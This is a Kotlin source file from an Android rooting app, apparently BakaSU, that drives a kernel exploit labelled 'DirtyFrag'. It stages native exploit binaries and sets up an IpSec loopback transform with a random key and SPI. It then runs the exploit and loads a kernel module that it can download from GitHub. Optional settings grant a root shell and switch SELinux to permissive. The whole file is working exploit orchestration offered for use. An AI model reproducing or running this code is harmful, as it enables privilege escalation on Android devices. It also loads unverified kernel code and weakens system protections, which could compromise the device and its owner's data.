package org.bakasu.bakasu.data.flash

import android.annotation.SuppressLint
import android.content.Context
import android.net.IpSecAlgorithm
import android.net.IpSecManager
import android.net.IpSecTransform
import android.net.Uri
import android.os.Build
import android.system.Os
import okhttp3.Request
import org.bakasu.bakasu.BuildConfig
import org.bakasu.bakasu.data.network.HttpClientProvider
import java.io.BufferedReader
import java.io.File
import java.io.FileOutputStream
import java.io.InputStreamReader
import java.net.DatagramSocket
import java.net.InetAddress
import java.security.SecureRandom

class DirtyFragJailbreakRunner(
    private val context: Context,
    private val httpClientProvider: HttpClientProvider,
) {
    fun run(
        lkmUri: String?,
        kmi: String?,
        selinuxEnforcing: Boolean,
        allowShell: Boolean,
        onFinish: (Boolean, Int) -> Unit,
        onStdout: (String) -> Unit,
        onStderr: (String) -> Unit,
    ) {
        if (File("/dev/df").exists()) {
            onStdout("- Already hooked (/dev/df exists), skipping")
            onFinish(false, 0)
            return
        }

        reportDeviceInfo(onStdout)

        val logTag = getSystemProperty("persist.log.tag", "")
        if (logTag.isNotEmpty() && logTag[0].uppercaseChar() == 'S') {
            onStderr("ERROR: Developer Options -> 'Log buffer size' is set to Off.")
            onStderr("Change it to any other value and retry.")
            onFinish(false, 2)
            return
        }

        val nativeLibDir = context.applicationInfo.nativeLibraryDir
        val dfrootBin = File(nativeLibDir, "libdfroot.so")
        val bootstrapBin = File(nativeLibDir, "libbootstrap.so")
        val ksudBin = File(nativeLibDir, "libksud.so")
        if (!dfrootBin.exists() || !bootstrapBin.exists() || !ksudBin.exists()) {
            onStderr("ERROR: DirtyFrag native binaries not found in $nativeLibDir (arm64-v8a required)")
            onFinish(false, 2)
            return
        }

        val deCtx = context.createDeviceProtectedStorageContext()
        val stageDir = deCtx.filesDir.parentFile ?: deCtx.filesDir
        if (!stageDir.exists()) stageDir.mkdirs()

        try {
            stageExecutable(ksudBin, File(stageDir, "ksud"))
            stageExecutable(bootstrapBin, File(stageDir, "bootstrap"))
            writeConfig(
                File(stageDir, "dfroot.conf"),
                packageName = context.packageName,
                selinuxEnforcing = selinuxEnforcing,
                allowShell = allowShell,
            )

            val koFile = File(stageDir, "jailbreak.ko")
            if (lkmUri != null) {
                onStdout("- Using local LKM file: $lkmUri")
                copyUriToFile(Uri.parse(lkmUri), koFile)
            } else {
                val resolvedKmi = kmi?.takeIf { it.isNotBlank() } ?: detectKmi()
                if (resolvedKmi == null) {
                    onStderr("ERROR: Failed to detect device KMI version (non-GKI kernel?)")
                    onFinish(false, 2)
                    return
                }
                onStdout("- Detected KMI: $resolvedKmi")
                onStdout("- Fetching LKM from GitHub...")
                if (!downloadLkmFromGitHub(resolvedKmi, koFile, onStdout, onStderr)) {
                    onFinish(false, 2)
                    return
                }
            }

            onStdout("- Post-exploit SELinux: ${if (selinuxEnforcing) "Enforcing" else "Permissive"}")
            onStdout("- Starting DirtyFrag exploit...")

            val ipsec = deCtx.getSystemService(Context.IPSEC_SERVICE) as? IpSecManager
                ?: error("IpSecManager unavailable (requires Android 9+)")

            val encapSock = ipsec.openUdpEncapsulationSocket()
            val loopback = InetAddress.getByName("127.0.0.1")
            val spiObj = ipsec.allocateSecurityParameterIndex(loopback)
            val aesKey = ByteArray(32).also { SecureRandom().nextBytes(it) }
            val senderPort = DatagramSocket().use { it.localPort }

            val transform = IpSecTransform.Builder(deCtx)
                .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                .setIpv4Encapsulation(encapSock, senderPort)
                .buildTransportModeTransform(loopback, spiObj)

            val exitCode = try {
                val cmd = listOf(
                    dfrootBin.absolutePath,
                    "--encap-port", encapSock.port.toString(),
                    "--sender-port", senderPort.toString(),
                    "--spi", Integer.toUnsignedString(spiObj.spi),
                    "--aes-key", aesKey.toHexString(),
                    "--ko", koFile.absolutePath,
                )
                val process = ProcessBuilder(cmd)
                    .redirectErrorStream(true)
                    .start()
                BufferedReader(InputStreamReader(process.inputStream)).use { reader ->
                    var line: String?
                    while (reader.readLine().also { line = it } != null) {
                        onStdout(line!!)
                    }
                }
                process.waitFor()
            } finally {
                transform.close()
                spiObj.close()
                encapSock.close()
            }

            onFinish(false, exitCode)
        } catch (t: Throwable) {
            onStderr("ERROR: ${t.message ?: t.javaClass.simpleName}")
            onFinish(false, 2)
        }
    }

    private fun reportDeviceInfo(onStdout: (String) -> Unit) {
        onStdout("* app version: ${BuildConfig.VERSION_NAME} (${BuildConfig.VERSION_CODE})")
        onStdout("* manufacturer: ${Build.MANUFACTURER}")
        onStdout("* model: ${Build.MODEL}")
        onStdout("* android version: ${Build.VERSION.RELEASE}")
        onStdout("* security patch: ${Build.VERSION.SECURITY_PATCH}")
        onStdout("* kernel version: ${Os.uname().release}")
    }

    private fun stageExecutable(src: File, dest: File) {
        src.inputStream().use { input ->
            FileOutputStream(dest).use { output ->
                input.copyTo(output)
            }
        }
        if (!dest.setExecutable(true, false)) {
            error("Failed to set executable permission on ${dest.absolutePath}")
        }
    }

    private fun writeConfig(
        dest: File,
        packageName: String,
        selinuxEnforcing: Boolean,
        allowShell: Boolean,
    ) {
        val content = buildString {
            appendLine("su_manager=$packageName")
            appendLine("selinux_enforcing=${if (selinuxEnforcing) 1 else 0}")
            appendLine("allow_shell=${if (allowShell) 1 else 0}")
        }
        dest.writeText(content)
    }

    private fun copyUriToFile(uri: Uri, dest: File) {
        val input = context.contentResolver.openInputStream(uri)
            ?: error("Unable to open selected LKM file")
        input.use { stream ->
            FileOutputStream(dest).use { out ->
                stream.copyTo(out)
            }
        }
        if (dest.length() == 0L) {
            error("Selected LKM file is empty")
        }
    }

    private fun detectKmi(): String? {
        val release = Os.uname().release
        val kverMatch = Regex("^(\\d+\\.\\d+)").find(release) ?: return null
        val kver = kverMatch.groupValues[1]
        val androidMatch = Regex("android(\\d+)").find(release)
        val androidVer = androidMatch?.groupValues?.get(1)
            ?: getSystemProperty("ro.vendor.build.version.release", Build.VERSION.RELEASE)
                .takeWhile { it.isDigit() }
                .takeIf { it.isNotEmpty() }
            ?: return null
        return "android$androidVer-$kver"
    }

    private fun downloadLkmFromGitHub(
        kmi: String,
        dest: File,
        onStdout: (String) -> Unit,
        onStderr: (String) -> Unit,
    ): Boolean {
        val urls = listOf(
            "https://github.com/mydaudat1/ExBakaSU/releases/latest/download/dfroot-$kmi.ko",
            "https://raw.githubusercontent.com/mydaudat1/ExBakaSU/main/lkm/dfroot-$kmi.ko",
        )
        val client = httpClientProvider.current()
        for (url in urls) {
            try {
                onStdout("  trying $url")
                val request = Request.Builder().url(url).build()
                client.newCall(request).execute().use { response ->
                    if (!response.isSuccessful) {
                        onStdout("  HTTP ${response.code} from $url")
                        return@use
                    }
                    response.body.byteStream().use { input ->
                        FileOutputStream(dest).use { output ->
                            input.copyTo(output)
                        }
                    }
                    if (dest.length() > 0L) {
                        onStdout("- Downloaded dfroot-$kmi.ko (${dest.length()} bytes)")
                        return true
                    }
                }
            } catch (t: Throwable) {
                onStdout("  download failed: ${t.message}")
            }
        }
        onStderr("ERROR: Failed to download dfroot-$kmi.ko from GitHub. Internet connection is required if you don't use a local LKM file.")
        return false
    }

    @SuppressLint("PrivateApi")
    private fun getSystemProperty(key: String, defaultValue: String): String = try {
        val cls = Class.forName("android.os.SystemProperties")
        cls.getMethod("get", String::class.java, String::class.java)
            .invoke(null, key, defaultValue) as? String ?: defaultValue
    } catch (_: Throwable) {
        defaultValue
    }

    private fun ByteArray.toHexString(): String = joinToString("") { "%02x".format(it) }
}
